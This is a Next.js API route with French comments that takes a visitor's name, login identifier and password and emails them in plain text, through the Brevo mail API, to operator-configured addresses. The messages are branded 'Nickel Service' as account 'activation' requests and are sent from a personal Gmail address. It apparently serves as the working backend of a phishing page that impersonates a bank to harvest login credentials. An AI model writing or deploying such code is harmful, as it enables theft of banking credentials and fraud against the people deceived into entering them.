import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  // --- ÉTAPE 1 : Vérification de la configuration ---
  const apiKey = process.env.BREVO_API_KEY;
  const destinataire = process.env.CONTACT_EMAIL_TO;

  if (!apiKey || !destinataire) {
    const missing = [];
    if (!apiKey) missing.push("BREVO_API_KEY");
    if (!destinataire) missing.push("CONTACT_EMAIL_TO");

    console.error("❌ CONFIGURATION MANQUANTE :", missing.join(", "));
    return NextResponse.json(
      { error: `Variables manquantes en production : ${missing.join(", ")}` },
      { status: 500 }
    );
  }

  // --- Découpage des destinataires (accepte une ou plusieurs adresses séparées par des virgules) ---
  const recipients = destinataire
    .split(",")
    .map((e) => e.trim())
    .filter(Boolean)
    .map((email) => ({ email }));

  if (recipients.length === 0) {
    console.error("❌ CONTACT_EMAIL_TO ne contient aucune adresse valide");
    return NextResponse.json(
      { error: "Aucun destinataire valide configuré." },
      { status: 500 }
    );
  }

  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    console.log("✅ Tentative d'envoi à :", recipients.map((r) => r.email).join(", "));

    // --- ÉTAPE 2 : Appel à Brevo ---
    const response = await fetch("https://api.brevo.com/v3/smtp/email", {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
      },
      body: JSON.stringify({
        sender: {
          name: "Nickel Service",
          email: "gbehiemar2004@gmail.com",
        },
        to: recipients,
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    // --- ÉTAPE 3 : Analyse de la réponse Brevo ---
    if (!response.ok) {
      const errorData = await response.json();
      console.error("❌ ERREUR BREVO (Statut", response.status, ") :", JSON.stringify(errorData));

      return NextResponse.json(
        { error: `Erreur Brevo : ${errorData.message || errorData.code || "Inconnue"}` },
        { status: response.status }
      );
    }

    const data = await response.json();
    console.log("✅ SUCCÈS BREVO :", data);
    return NextResponse.json({ ok: true });

  } catch (err: any) {
    console.error("❌ ERREUR SERVEUR INATTENDUE :", err);
    return NextResponse.json(
      { error: `Erreur serveur : ${err.message || "Inconnue"}` },
      { status: 500 }
    );
  }
}
